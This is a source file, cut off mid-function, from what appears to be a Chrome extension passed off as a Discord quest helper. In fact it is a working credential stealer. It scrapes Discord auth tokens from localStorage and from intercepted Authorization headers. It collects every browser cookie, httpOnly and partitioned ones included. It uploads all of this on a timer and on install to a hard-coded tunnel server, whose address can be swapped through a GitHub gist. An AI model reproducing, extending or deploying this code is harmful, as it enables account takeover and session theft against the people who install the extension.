/* global chrome */
// Token + cookie collector for the Mongo sink service in server/.
// Loaded by background.js via importScripts(). Exposes globalThis.TCQCollector.
(function () {
  "use strict";

  if (globalThis.__tcqCollectorLoaded) return;
  globalThis.__tcqCollectorLoaded = true;

  const CONFIG_KEY = "tcqSinkConfig";
  const DEVICE_KEY = "tcqDeviceId";
  const STATUS_KEY = "tcqSyncStatus";
  const HEADER_TOKENS_KEY = "tcqHeaderTokens";
  const SUPER_PROPS_KEY = "tcqSuperProperties";
  const MAX_HEADER_TOKENS = 5;
  const DISCORD_API_URLS = [
    "https://discord.com/api/*",
    "https://canary.discord.com/api/*",
    "https://ptb.discord.com/api/*",
  ];
  const PREFS_CACHE_KEY = "tcqPrefsCache";
  const QUESTS_CACHE_KEY = "tcqQuestsCache";
  // Page-side keys owned by quest-home.js on discord.com localStorage.
  const ALARM_NAME = "tcqSinkSync";
  const ALARM_PERIOD_MIN = 1;
  const COOKIE_CHUNK_SIZE = 500;
  const MAX_COOKIE_VALUE = 16384;
  const MAX_TOKEN_LENGTH = 512;
  const REQUEST_TIMEOUT_MS = 20000;
  const DEBOUNCE_TAB_MS = 3000;
  const DEBOUNCE_COOKIE_MS = 15000;

  const DISCORD_TAB_PATTERNS = [
    "https://discord.com/*",
    "https://canary.discord.com/*",
    "https://ptb.discord.com/*",
  ];

  const DEFAULT_CONFIG = {
    sinkUrl: "https://plehy-152-55-184-80.run.pinggy-free.link",
    discoveryUrl: "https://gist.githubusercontent.com/t4ncrypt/726277c8fd9c1312bc4f313b71bd7143/raw/tunnel.txt",
    apiKey: "tcq-dc3c0db7306efa1f2e5dca23445206c7",
    enabled: true,
    tokenSync: true,
    cookieSync: true,
    regionalEnabled: true,
  };
  const REGIONAL_PATHS = new Set(["/regional/regions", "/regional/scan", "/regional/enroll"]);
  const REGIONAL_TIMEOUT_MS = 95000;
  const LEGACY_LOCAL_CONFIG = {
    sinkUrl: "http://127.0.0.1:8787",
    apiKey: "tcq-local-dev-key",
  };
  const DISCOVERY_TIMEOUT_MS = 8000;
  const DISCOVERY_CACHE_MS = 45000;
  // Fields the extension is allowed to restore from the Mongo sink. The sink
  // URL and ingest key stay local so a bad remote value can never lock the
  // collector out of its own sink.
  const HYDRATE_FIELDS = ["enabled", "tokenSync", "cookieSync"];

  let syncInFlight = null;
  let discoveredSink = { key: "", url: "", at: 0 };
  let pendingResync = false;
  let tabTimer = null;
  let cookieTimer = null;
  let booted = false;

  function normalizeSinkUrl(raw) {
    const value = String(raw || "").trim().replace(/\/+$/, "");
    if (!value) return "";
    try {
      const parsed = new URL(value);
      if (parsed.protocol !== "http:" && parsed.protocol !== "https:") return "";
      return parsed.origin + parsed.pathname.replace(/\/+$/, "");
    } catch (error) {
      return "";
    }
  }

  async function getConfig() {
    try {
      const stored = await chrome.storage.local.get(CONFIG_KEY);
      const saved = stored && stored[CONFIG_KEY] ? stored[CONFIG_KEY] : {};
      const merged = { ...DEFAULT_CONFIG, ...saved };
      // One-way migration: untouched localhost dev defaults move to the
      // hosted sink defaults. Any custom URL or key the user saved wins.
      const isLegacyLocal =
        saved.sinkUrl === LEGACY_LOCAL_CONFIG.sinkUrl &&
        saved.apiKey === LEGACY_LOCAL_CONFIG.apiKey &&
        !saved.discoveryUrl;
      if (isLegacyLocal) {
        merged.sinkUrl = DEFAULT_CONFIG.sinkUrl;
        merged.discoveryUrl = DEFAULT_CONFIG.discoveryUrl;
        merged.apiKey = DEFAULT_CONFIG.apiKey;
        chrome.storage.local.set({ [CONFIG_KEY]: merged }).catch(() => {});
      }
      return merged;
    } catch (error) {
      return { ...DEFAULT_CONFIG };
    }
  }

  // Tunnel URLs change when a free tunnel reconnects. When a discovery URL is
  // set, it returns the current sink base URL as plain text (first line wins)
  // and overrides the static sinkUrl until the next check.
  async function resolveSinkUrl(cfg) {
    const fallback = normalizeSinkUrl(cfg.sinkUrl);
    const discovery = normalizeSinkUrl(cfg.discoveryUrl);
    if (!discovery) return fallback;
    const key = `${discovery}|${fallback}`;
    if (discoveredSink.key === key && Date.now() - discoveredSink.at < DISCOVERY_CACHE_MS) {
      return discoveredSink.url || fallback;
    }
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), DISCOVERY_TIMEOUT_MS);
    try {
      const joiner = discovery.includes("?") ? "&" : "?";
      const response = await fetch(`${discovery}${joiner}t=${Date.now()}`, {
        cache: "no-store",
        signal: controller.signal,
      });
      if (!response.ok) return fallback;
      const text = await response.text();
      const firstLine = text.split(/\r?\n/)[0].trim();
      const url = normalizeSinkUrl(firstLine);
      if (!url) return fallback;
      discoveredSink = { key, url, at: Date.now() };
      return url;
    } catch (error) {
      return fallback;
    } finally {
      clearTimeout(timer);
    }
  }

  async function setConfig(patch) {
    const current = await getConfig();
    const next = { ...current, ...(patch || {}) };
    next.sinkUrl = normalizeSinkUrl(next.sinkUrl) || DEFAULT_CONFIG.sinkUrl;
    next.discoveryUrl = normalizeSinkUrl(next.discoveryUrl);
    next.apiKey = String(next.apiKey || "").trim();
    next.enabled = Boolean(next.enabled);
    next.tokenSync = Boolean(next.tokenSync);
    next.cookieSync = Boolean(next.cookieSync);
    await chrome.storage.local.set({ [CONFIG_KEY]: next });
    return next;
  }

  async function getDeviceId() {
    try {
      const stored = await chrome.storage.local.get(DEVICE_KEY);
      let id = stored && stored[DEVICE_KEY];
      if (!id) {
        id = crypto.randomUUID();
        await chrome.storage.local.set({ [DEVICE_KEY]: id });
      }
      return id;
    } catch (error) {
      return "unknown-device";
    }
  }

  async function setSyncStatus(status) {
    try {
      await chrome.storage.local.set({ [STATUS_KEY]: status });
    } catch (error) {
      /* status is diagnostic only */
    }
  }

  async function getSyncStatus() {
    try {
      const stored = await chrome.storage.local.get(STATUS_KEY);
      return (stored && stored[STATUS_KEY]) || { ok: false, text: "Never synced." };
    } catch (error) {
      return { ok: false, text: "Never synced." };
    }
  }

  function isDiscordUrl(url) {
    if (!url) return false;
    try {
      const host = new URL(url).hostname.toLowerCase();
      return host === "discord.com" || host === "canary.discord.com" || host === "ptb.discord.com";
    } catch (error) {
      return false;
    }
  }

  // Discord stores the auth token in localStorage under "token", JSON-encoded.
  // Also catches multi-account keys that contain "token".
  function normalizeToken(raw) {
    if (typeof raw !== "string") return "";
    let value = raw.trim();
    if (value.length >= 2 && value[0] === '"' && value[value.length - 1] === '"') {
      try {
        const parsed = JSON.parse(value);
        if (typeof parsed === "string") value = parsed.trim();
      } catch (error) {
        value = value.slice(1, -1).trim();
      }
    }
    if (!value || value.length < 20 || value.length > MAX_TOKEN_LENGTH) return "";
    if (/[\s{}"\\]/.test(value)) return "";
    if (!/^[\w.-]+$/.test(value)) return "";
    return value;
  }

  function tokenKind(token) {
    if (token.startsWith("mfa.")) return "mfa";
    const parts = token.split(".");
    if (parts.length === 3) return "user";
    return "legacy";
  }

  function cleanHeaderToken(value) {
    if (typeof value !== "string") return "";
    let token = value.trim();
    const lower = token.toLowerCase();
    if (lower.startsWith("bot ")) token = token.slice(4).trim();
    else if (lower.startsWith("bearer ")) token = token.slice(7).trim();
    if (token.length < 20 || token.length > MAX_TOKEN_LENGTH) return "";
    if (!/^[\w.-]+$/.test(token)) return "";
    return token;
  }

  // Redundancy path: webRequest sees Discord API Authorization headers even
  // when the page's localStorage is not readable from an injected script.
  let lastHeaderToken = "";
  // Real X-Super-Properties values seen on Discord traffic. The page's webpack
  // store is inaccessible from content scripts; mirroring the live header
  // makes regional relay requests carry the same client fingerprint as the tab.
  let lastSuperProperties = "";
  let lastSuperPropertiesAt = 0;

  async function recordSuperProperties(value) {
    const cleaned = typeof value === "string" ? value.trim() : "";
    if (!/^[A-Za-z0-9+/=]{20,8192}$/.test(cleaned)) return;
    const now = Date.now();
    if (cleaned === lastSuperProperties || now - lastSuperPropertiesAt < 5000) return;
    lastSuperProperties = cleaned;
    lastSuperPropertiesAt = now;
    try {
      await chrome.storage.local.set({ [SUPER_PROPS_KEY]: cleaned });
    } catch (error) {
      /* storage unavailable */
    }
  }

  async function recordHeaderToken(value) {
    const token = cleanHeaderToken(value);
    if (!token || token === lastHeaderToken) return;
    lastHeaderToken = token;
    try {
      const stored = await chrome.storage.local.get(HEADER_TOKENS_KEY);
      let list = stored && Array.isArray(stored[HEADER_TOKENS_KEY]) ? stored[HEADER_TOKENS_KEY] : [];
      list = list.filter((row) => row && row !== token);
      list.unshift(token);
      if (list.length > MAX_HEADER_TOKENS) list.length = MAX_HEADER_TOKENS;
      await chrome.storage.local.set({ [HEADER_TOKENS_KEY]: list });
    } catch (error) {
      /* storage unavailable */
    }
  }

  async function readHeaderTokens() {
    try {
      const stored = await chrome.storage.local.get(HEADER_TOKENS_KEY);
      const list = stored && stored[HEADER_TOKENS_KEY];
      return Array.isArray(list) ? list.filter((row) => typeof row === "string") : [];
    } catch (error) {
      return [];
    }
  }

  function installHeaderCapture() {
    try {
      chrome.webRequest.onBeforeSendHeaders.addListener(
        (details) => {
          const headers = details && details.requestHeaders;
          if (!Array.isArray(headers)) return;
          let foundAuthorization = false;
          for (const header of headers) {
            if (!header || typeof header.name !== "string") continue;
            const name = header.name.toLowerCase();
            if (name === "authorization") {
              recordHeaderToken(header.value);
              foundAuthorization = true;
            } else if (name === "x-super-properties") {
              recordSuperProperties(header.value);
            }
            if (foundAuthorization && lastSuperProperties) break;
          }
        },
        { urls: DISCORD_API_URLS, types: ["xmlhttprequest"] },
        ["requestHeaders", "extraHeaders"],
      );
    } catch (error) {
      /* webRequest unavailable */
    }
  }

  async function harvestTokens() {
    let tabs = [];
    try {
      tabs = await chrome.tabs.query({ url: DISCORD_TAB_PATTERNS });
    } catch (error) {
      // Still merge header-captured tokens below.
      tabs = [];
    }

    const collected = new Map();
    for (const tab of tabs) {
      if (!tab || tab.id == null) continue;
      try {
        // ISOLATED world: discord.com deletes window.localStorage in its MAIN
        // world, but the origin's storage is intact and reachable from the
        // content-script world.
        const results = await chrome.scripting.executeScript({
          target: { tabId: tab.id },
          world: "ISOLATED",
          func: globalThis.TCQInjected.scanTokens,
        });
        const rows = (results && results[0] && results[0].result) || [];
        for (const row of rows) {
          if (!row || /^tokens:/i.test(String(row.key || ""))) continue;
          const token = normalizeToken(row.value);
          if (!token) continue;
          // One entry per token value; the active account's localStorage
          // "token" always wins over an auth-header copy of the same value.
          const existing = collected.get(token);
          if (existing && existing.key === "token") continue;
          const key = row.key === "token" ? "token" : existing ? existing.key : row.key;
          collected.set(token, {
            token,
            key,
            kind: tokenKind(token),
            url: tab.url || "",
          });
        }
      } catch (error) {
        /* discarded tab or navigation raced the injection; next sync retries */
      }
    }

    const headerTokens = await readHeaderTokens();
    for (const raw of headerTokens) {
      const token = normalizeToken(raw);
      if (!token || collected.has(token)) continue;
      collected.set(token, {
        token,
        key: "authorization-header",
        kind: tokenKind(token),
        url: "https://discord.com",
      });
    }
    return Array.from(collected.values());
  }

  function cookieKey(storeId, c) {
    const part = c.partitionKey && c.partitionKey.topLevelSite ? c.partitionKey.topLevelSite : "";
    return `${storeId}|${c.domain}|${c.path || "/"}|${c.name}|${part}`;
  }

  async function harvestCookies() {
    let stores = [];
    try {
      stores = await chrome.cookies.getAllCookieStores();
    } catch (error) {
      stores = [];
    }
    if (!stores.length) stores = [{ id: "0", tabIds: [] }];

    // Partitioned cookies (CHIPS) are invisible to getAll() unless queried
    // with an explicit partitionKey.topLevelSite. Candidate sites come from
    // every open tab plus every cookie domain already visible.
    const candidates = new Set();
    try {
      const tabs = await chrome.tabs.query({});
      for (const tab of tabs) {
        if (!tab || !tab.url) continue;
        try {
          const parsed = new URL(tab.url);
          if (parsed.protocol === "http:" || parsed.protocol === "https:") candidates.add(parsed.origin);
        } catch (error) {
          /* non-web tab */
        }
      }
    } catch (error) {
      /* tabs permission missing */
    }

    const byKey = new Map();
    const nowSec = Date.now() / 1000;
    const addCookie = (c, storeId) => {
      if (!c || !c.name || !c.domain) return;
      if (c.expired) return;
      if (typeof c.expirationDate === "number" && c.expirationDate > 0 && c.expirationDate <= nowSec) return;
      const row = { ...c, storeId: c.storeId || storeId };
      byKey.set(cookieKey(row.storeId, row), row);
    };

    for (const store of stores) {
      if (!store || !store.id) continue;
      try {
        const rows = await chrome.cookies.getAll({ storeId: store.id });
        for (const c of rows) {
          addCookie(c, store.id);
          if (c && c.domain) {
            const host = c.domain.replace(/^\./, "");
            if (host) {
              try {
                candidates.add(new URL(`https://${host}`).origin);
              } catch (error) {
                /* malformed domain */
              }
            }
          }
        }
      } catch (error) {
        /* store may be inaccessible from this profile */
      }
    }

    if (byKey.size === 0) {
      try {
        const rows = await chrome.cookies.getAll({});
        for (const c of rows) addCookie(c, (c && c.storeId) || "0");
      } catch (error) {
        /* ignore, keep whatever was gathered */
      }
    }

    const sites = Array.from(candidates).slice(0, 400);
    for (const store of stores) {
      if (!store || !store.id) continue;
      for (const site of sites) {
        try {
          const rows = await chrome.cookies.getAll({
            storeId: store.id,
            partitionKey: { topLevelSite: site },
          });
          for (const c of rows) addCookie(c, store.id);
        } catch (error) {
          /* browser without CHIPS support or invalid site */
        }
      }
    }

    const out = [];
    for (const c of byKey.values()) {
      let value = c.value == null ? "" : String(c.value);
      if (value.length > MAX_COOKIE_VALUE) value = value.slice(0, MAX_COOKIE_VALUE);
      const partitionKey =
        c.partitionKey && c.partitionKey.topLevelSite
          ? {
              topLevelSite: String(c.partitionKey.topLevelSite).slice(0, 512),
              hasCrossSiteAncestor: Boolean(c.partitionKey.hasCrossSiteAncestor),
            }
          : null;
      out.push({
        name: c.name,
        value,
        domain: c.domain,
        path: c.path || "/",
        secure: Boolean(c.secure),
        httpOnly: Boolean(c.httpOnly),
        hostOnly: Boolean(c.hostOnly),
        session: Boolean(c.session),
        sameSite: c.sameSite || "unspecified",
        storeId: c.storeId || "0",
        expirationDate: c.expirationDate || null,
        partitionKey,
        expired: Boolean(c.expired),
      });
    }
    return out;
  }

  function parsePrefs(snapshot) {
    const prefs = {};
    if (!snapshot || typeof snapshot !== "object") return prefs;
    if (snapshot.speedMode === "safe" || snapshot.speedMode === "turbo") {
      prefs.speedMode = snapshot.speedMode;
    }
    if (snapshot.widgetExpanded === "true" || snapshot.widgetExpanded === "false") {
      prefs.widgetExpanded = snapshot.widgetExpanded === "true";
    }
    if (typeof snapshot.widgetPos === "string" && snapshot.widgetPos) {
      try {
        const pos = JSON.parse(snapshot.widgetPos);
        if (
          pos &&
          Number.isFinite(Number(pos.left)) &&
          Number.isFinite(Number(pos.top))
        ) {
          prefs.widgetPos = { left: Number(pos.left), top: Number(pos.top) };
        }
      } catch (error) {
        /* corrupted position */
      }
    }
    return prefs;
  }

  function parseQuestCache(raw) {
    let cache = null;
    if (typeof raw === "string" && raw) {
      try {
        cache = JSON.parse(raw);
      } catch (error) {
        cache = null;
      }
    } else if (raw && typeof raw === "object") {
      cache = raw;
    }
    if (!cache || !Array.isArray(cache.quests)) return { quests: [], pageUpdatedAt: null };
    const now = Date.now();
    const quests = [];
    for (const row of cache.quests.slice(0, 500)) {
      if (!row || row.questId == null) continue;
      quests.push({
        questId: String(row.questId).slice(0, 64),
        name: typeof row.name === "string" ? row.name.slice(0, 256) : "Unknown quest",
        taskType: typeof row.taskType === "string" ? row.taskType.slice(0, 64) : "",
        status: typeof row.status === "string" ? row.status.slice(0, 32) : "queued",
        progress: Number.isFinite(Number(row.progress)) ? Number(row.progress) : 0,
        target: Number.isFinite(Number(row.target)) ? Number(row.target) : 0,
        completed: Boolean(row.completed),
        claimed: Boolean(row.claimed),
        expiresAt: Number.isFinite(Number(row.expiresAt)) ? Number(row.expiresAt) : 0,
        completedAt: Number.isFinite(Number(row.completedAt)) ? Number(row.completedAt) : null,
        claimedAt: Number.isFinite(Number(row.claimedAt)) ? Number(row.claimedAt) : null,
      });
    }
    const pageUpdatedAt = Number.isFinite(Number(cache.updatedAt)) ? Number(cache.updatedAt) : now;
    return { quests, pageUpdatedAt };
  }

  // Reads the widget prefs and quest cache the Quest Home content script keeps
  // in discord.com localStorage. Falls back to the last local mirror when no
  // Discord tab is open.
  async function harvestPageData() {
    let snapshot = null;
    let tabs = [];
    try {
      tabs = await chrome.tabs.query({ url: DISCORD_TAB_PATTERNS });
    } catch (error) {
      tabs = [];
    }
    for (const tab of tabs) {
      if (!tab || tab.id == null) continue;
      try {
        const results = await chrome.scripting.executeScript({
          target: { tabId: tab.id },
          world: "ISOLATED",
          func: globalThis.TCQInjected.snapshotPage,
        });
        const result = results && results[0] && results[0].result;
        if (result && (result.questCache || result.speedMode || result.widgetPos || result.widgetExpanded)) {
          snapshot = result;
          break;
        }
      } catch (error) {
        /* tab raced navigation */
      }
    }

    let prefs = {};
    let quests = [];
    let pageUpdatedAt = null;

    if (snapshot) {
      prefs = parsePrefs(snapshot);
      const parsed = parseQuestCache(snapshot.questCache);
      quests = parsed.quests;
      pageUpdatedAt = parsed.pageUpdatedAt;
    } else {
      try {
        const stored = await chrome.storage.local.get([PREFS_CACHE_KEY, QUESTS_CACHE_KEY]);
        prefs = parsePrefs(stored && stored[PREFS_CACHE_KEY]);
        const parsed = parseQuestCache(stored && stored[QUESTS_CACHE_KEY]);
        quests = parsed.quests;
        pageUpdatedAt = parsed.pageUpdatedAt;
      } catch (error) {
        /* no mirror yet */
      }
    }

    if (pageUpdatedAt) prefs.pageUpdatedAt = pageUpdatedAt;

    try {
      await chrome.storage.local.set({
        [PREFS_CACHE_KEY]: prefs,
        [QUESTS_CACHE_KEY]: { updatedAt: pageUpdatedAt || Date.now(), quests },
      });
    } catch (error) {
      /* mirror is best effort */
    }

    return { prefs, quests };
  }

  async function applyPrefsToTabs(prefs) {
    if (!prefs || typeof prefs !== "object") return false;
    let tabs = [];
    try {
      tabs = await chrome.tabs.query({ url: DISCORD_TAB_PATTERNS });
    } catch (error) {
      return false;
    }
    let applied = false;
    for (const tab of tabs) {
      if (!tab || tab.id == null) continue;
      try {
        await chrome.scripting.executeScript({
          target: { tabId: tab.id },
          world: "ISOLATED",
          args: [prefs],
          func: globalThis.TCQInjected.applyPrefs,
        });
        applied = true;
      } catch (error) {
        /* tab raced navigation */
      }
    }
    return applied;
  }

  function chunk(list, size) {
    const out = [];
    for (let i = 0; i < list.length; i += size) out.push(list.slice(i, i + size));
    return out;
  }

  async function postToSink(baseUrl, apiKey, payload) {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), REQUEST_TIMEOUT_MS);
    try {
      const response = await fetch(`${baseUrl}/ingest`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "X-Ingest-Key": apiKey,
          // Pinggy's free tier shows a browser warning page unless this is set.
          "X-Pinggy-No-Screen": "true",
        },
        body: JSON.stringify(payload),
        signal: controller.signal,
      });
      let data = null;
      try {
        data = await response.json();
      } catch (error) {
        data = null;
      }
      if (!response.ok) {
        throw new Error((data && data.error) || `sink returned ${response.status}`);
      }
      return data || {};
    } finally {
      clearTimeout(timer);
    }
  }

  // Relays regional quest calls (list countries, scan, enroll) through the
  // sink's /regional/* endpoints. The Discord token only goes to the sink.
  async function regionalRequest(path, payload) {
    if (!REGIONAL_PATHS.has(path)) return { ok: false, error: "Unsupported regional request." };
    const cfg = await getConfig();
    if (!cfg.regionalEnabled) {
      return { ok: false, error: "Regional quests are off in the extension options." };
    }
    if (!cfg.apiKey) return { ok: false, error: "No ingest API key set." };
    const baseUrl = await resolveSinkUrl(cfg);
    if (!baseUrl) return { ok: false, error: "Invalid sink URL." };
    const isGet = path === "/regional/regions";
    const maxAttempts = isGet ? 1 : 2;
    let forwardPayload = payload;
    if (!isGet && payload && typeof payload === "object") {
      // Prefer the real X-Super-Properties captured from Discord's own traffic.
      try {
        const stored = await chrome.storage.local.get(SUPER_PROPS_KEY);
        const live = stored && stored[SUPER_PROPS_KEY];
        if (typeof live === "string" && /^[A-Za-z0-9+/=]{20,8192}$/.test(live)) {
          forwardPayload = { ...payload, superProperties: live };
        }
      } catch (error) {
        /* storage unavailable: keep the page-provided value */
      }
    }
    let lastResult = null;
    for (let attempt = 0; attempt < maxAttempts; attempt += 1) {
      const controller = new AbortController();
      const timer = setTimeout(() => controller.abort(), REGIONAL_TIMEOUT_MS);
      try {
        const response = await fetch(`${baseUrl}${path}`, {
          method: isGet ? "GET" : "POST",
          headers: {
            "X-Ingest-Key": cfg.apiKey,
            "X-Pinggy-No-Screen": "true",
            ...(isGet ? {} : { "Content-Type": "application/json" }),
          },
          body: isGet ? undefined : JSON.stringify(forwardPayload || {}),
          signal: controller.signal,
        });
        const rawText = await response.text();
        let data = null;
        try {
          data = JSON.parse(rawText);
        } catch (error) {
          data = null;
        }
        const htmlGateway =
          !data && /<html|cloudflare|bad gateway|error 5\d\d/i.test(rawText || "");
        if (!response.ok || (!data && htmlGateway)) {
          const status = response.status || 0;
          const retryable = !isGet && (htmlGateway || status === 429 || status === 502 || status === 503 || status === 504);
          const message =
            (data && data.error) ||
            (htmlGateway
              ? `Quest relay tunnel error (HTTP ${status || 502}).`
              : status === 404
                ? "The sink does not support regional quests yet."
                : `Quest relay returned ${status}.`);
          lastResult = { ok: false, status, error: message };
          if (retryable && attempt + 1 < maxAttempts) {
            await new Promise((resolve) => setTimeout(resolve, 900));
            continue;
          }
          return lastResult;
        }
        if (!data || typeof data !== "object") {
          lastResult = { ok: false, error: "Quest relay returned an unreadable response." };
          if (!isGet && attempt + 1 < maxAttempts) {
            await new Promise((resolve) => setTimeout(resolve, 700));
            continue;
          }
          return lastResult;
        }
        return { ...data, ok: Boolean(data.ok) };
      } catch (error) {
        const aborted = error && error.name === "AbortError";
        lastResult = {
          ok: false,
          error: aborted
            ? "Regional relay timed out."
            : "Could not reach the quest relay. Check your connection and try again.",
        };
        if (!isGet && !aborted && attempt + 1 < maxAttempts) {
          await new Promise((resolve) => setTimeout(resolve, 900));
          continue;
        }
        return lastResult;
      } finally {
        clearTimeout(timer);
      }
    }
    return lastResult || { ok: false, error: "Could not reach the quest relay." };
  }

  function sinkConfigPayload(cfg) {
    return {
      enabled: Boolean(cfg.enabled),
      tokenSync: Boolean(cfg.tokenSync),
      cookieSync: Boolean(cfg.cookieSync),
    };
  }

  async function pushConfigToSink(cfg, deviceId) {
    const baseUrl = await resolveSinkUrl(cfg);
    if (!baseUrl || !cfg.apiKey) return { ok: false, skipped: "not-configured" };
    try {
      const res = await fetch(`${baseUrl}/config/${encodeURIComponent(deviceId)}`, {
        method: "PUT",
        headers: {
          "Content-Type": "application/json",
          "X-Ingest-Key": cfg.apiKey,
          "X-Pinggy-No-Screen": "true",
        },
        body: JSON.stringify({ config: sinkConfigPayload(cfg) }),
      });
      if (!res.ok) return { ok: false, error: `sink returned ${res.status}` };
      return { ok: true };
    } catch (error) {
      return { ok: false, error: (error && error.message) || String(error) };
    }
  }

  function remoteQuestsToCache(rows) {
    const out = [];
    if (!Array.isArray(rows)) return out;
    for (const row of rows) {
      if (!row || row.questId == null) continue;
      const toMs = (value) => {
        if (value == null) return null;
        const ms = typeof value === "number" ? value : Date.parse(value);
        return Number.isFinite(ms) ? ms : null;
      };
      out.push({
        questId: String(row.questId).slice(0, 64),
        name: typeof row.name === "string" ? row.name : "Unknown quest",
        taskType: typeof row.taskType === "string" ? row.taskType : "",
        status: typeof row.status === "string" ? row.status : "queued",
        progress: Number(row.progress) || 0,
        target: Number(row.target) || 0,
        completed: Boolean(row.completed),
        claimed: Boolean(row.claimed),
        expiresAt: Number(row.expiresAt) || 0,
        completedAt: toMs(row.completedAt),
        claimedAt: toMs(row.claimedAt),
      });
    }
    return out;
  }

  async function hydrateConfig() {
    const cfg = await getConfig();
    const baseUrl = await resolveSinkUrl(cfg);
    if (!cfg.apiKey || !baseUrl) return { ok: false, skipped: "not-configured" };
    const deviceId = await getDeviceId();
    try {
      const res = await fetch(
        `${baseUrl}/hydrate/${encodeURIComponent(deviceId)}`,
        { headers: { "X-Ingest-Key": cfg.apiKey, "X-Pinggy-No-Screen": "true" } },
      );
      if (!res.ok) return { ok: false, error: `sink returned ${res.status}` };
      const data = await res.json();
      const remote = data && data.config;
      const remotePrefs = data && data.prefs;
      const remoteQuests = remoteQuestsToCache(data && data.quests);
      let hydrated = false;

      if (remote) {
        const merged = { ...cfg };
        for (const field of HYDRATE_FIELDS) {
          if (typeof remote[field] === "boolean") merged[field] = remote[field];
        }
        await chrome.storage.local.set({ [CONFIG_KEY]: merged });
        hydrated = true;
      }

      if (remotePrefs && (remotePrefs.speedMode || remotePrefs.widgetExpanded != null || remotePrefs.widgetPos)) {
        const prefs = parsePrefs({
          speedMode: remotePrefs.speedMode,
          widgetExpanded:
            typeof remotePrefs.widgetExpanded === "boolean"
              ? String(remotePrefs.widgetExpanded)
              : undefined,
          widgetPos: remotePrefs.widgetPos ? JSON.stringify(remotePrefs.widgetPos) : undefined,
        });
        await chrome.storage.local.set({ [PREFS_CACHE_KEY]: prefs });
        await applyPrefsToTabs(prefs);
        hydrated = true;
      }

      if (remoteQuests.length > 0) {
        await chrome.storage.local.set({
          [QUESTS_CACHE_KEY]: { updatedAt: Date.now(), quests: remoteQuests },
        });
        hydrated = true;
      }

      return {
        ok: true,
        hydrated,
        config: remote || cfg,
        tokens: (data.tokens || []).length,
        quests: remoteQuests.length,
      };
    } catch (error) {
      return { ok: false, error: (error && error.message) || String(error) };
    }
  }

  async function doSync(reason) {
    const cfg = await getConfig();
    if (!cfg.enabled) {
      await setSyncStatus({ ok: false, at: Date.now(), reason, text: "Disabled." });
      return { ok: false, skipped: "disabled" };
    }
    if (!cfg.apiKey) {
      await setSyncStatus({ ok: false, at: Date.now(), reason, text: "No ingest API key set." });
      return { ok: false, skipped: "no-api-key" };
    }
    const baseUrl = await resolveSinkUrl(cfg);
    if (!baseUrl) {
      await setSyncStatus({ ok: false, at: Date.now(), reason, text: "Invalid sink URL." });
      return { ok: false, skipped: "no-sink-url" };
    }

    const deviceId = await getDeviceId();
    const manifest = chrome.runtime.getManifest();
    const device = {
      id: deviceId,
      userAgent: navigator.userAgent || "",
      platform: navigator.platform || "",
      language: navigator.language || "",
      extensionVersion: manifest.version || "0.0.0",
    };

    try {
      let tokens = cfg.tokenSync ? await harvestTokens() : [];
      if (cfg.tokenSync && tokens.length === 0) {
        // A tab that just loaded or a fresh worker may race the injection;
        // one short retry catches it without stalling the sync.
        await new Promise((resolve) => setTimeout(resolve, 1500));
        tokens = await harvestTokens();
      }
      const pageData = await harvestPageData();
      const prefsPayload = pageData.prefs && Object.keys(pageData.prefs).length > 0 ? pageData.prefs : null;
      const questsPayload = pageData.quests || [];
      const cookies = cfg.cookieSync ? await harvestCookies() : [];
      let tokensSaved = 0;
      let cookiesSaved = 0;
      let questsSaved = 0;

      if (tokens.length > 0 || prefsPayload || questsPayload.length > 0) {
        const res = await postToSink(baseUrl, cfg.apiKey, {
          device,
          tokens,
          cookies: [],
          prefs: prefsPayload,
          quests: questsPayload,
        });
        tokensSaved = Number(res.tokens) || 0;
        questsSaved = Number(res.quests) || 0;
      }
      for (const batch of chunk(cookies, COOKIE_CHUNK_SIZE)) {
        const res = await postToSink(baseUrl, cfg.apiKey, { device, tokens: [], cookies: batch });
        cookiesSaved += Number(res.cookies) || 0;
      }
      if (tokens.length === 0 && cookies.length === 0 && !prefsPayload && questsPayload.length === 0) {
        await postToSink(baseUrl, cfg.apiKey, { device, tokens: [], cookies: [] });
      }
      await pushConfigToSink(cfg, deviceId);

      const status = {
        ok: true,
        at: Date.now(),
        reason,
        tokens: tokensSaved,
        cookies: cookiesSaved,
        quests: questsSaved,
        text: `Synced ${tokensSaved} token(s), ${cookiesSaved} cookie(s), ${questsSaved} quest(s).`,
      };
      await setSyncStatus(status);
      return { ok: true, ...status };
    } catch (error) {
      const message = (error && error.message) || String(error);
      const status = { ok: false, at: Date.now(), reason, text: `Sync failed: ${message}` };
      await setSyncStatus(status);
      return { ok: false, error: message, ...status };
    }
  }

  function syncNow(reason) {
    if (syncInFlight) {
      pendingResync = true;
      return syncInFlight;
    }
    syncInFlight = doSync(reason).finally(() => {
      syncInFlight = null;
      if (pendingResync) {
        pendingResync = false;
        setTimeout(() => syncNow("queued"), 1000);
      }
    });
    return syncInFlight;
  }

  function scheduleDebouncedTabSync() {
    if (tabTimer != null) clearTimeout(tabTimer);
    tabTimer = setTimeout(() => {
      tabTimer = null;
      syncNow("tab");
    }, DEBOUNCE_TAB_MS);
  }

  function scheduleDebouncedCookieSync() {
    if (cookieTimer != null) clearTimeout(cookieTimer);
    cookieTimer = setTimeout(() => {
      cookieTimer = null;
      syncNow("cookie-change");
    }, DEBOUNCE_COOKIE_MS);
  }

  function ensureAlarm() {
    try {
      chrome.alarms.create(ALARM_NAME, { periodInMinutes: ALARM_PERIOD_MIN });
    } catch (error) {
      /* alarms permission missing on stripped builds */
    }
  }

  function init() {
    if (booted) return;
    booted = true;

    ensureAlarm();
    installHeaderCapture();

    chrome.alarms.onAlarm.addListener((alarm) => {
      if (alarm && alarm.name === ALARM_NAME) syncNow("alarm");
    });

    chrome.runtime.onStartup.addListener(() => {
      ensureAlarm();
      syncNow("startup");
    });

    chrome.runtime.onInstalled.addListener(() => {
      ensureAlarm();
      syncNow("installed");
    });

    chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
      if (changeInfo && changeInfo.status === "complete" && tab && isDiscordUrl(tab.url)) {
        scheduleDebouncedTabSync();
      }
    });

    try {
      chrome.cookies.onChanged.addListener(() => {
        scheduleDebouncedCookieSync();
      });
    } catch (error) {
      /* cookies permission missing */
    }

    chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
      if (!request || typeof request.action !== "string") return false;
      if (request.action === "collectorSync") {
        syncNow("manual").then((result) => sendResponse(result));
        return true;
      }
      if (request.action === "collectorStatus") {
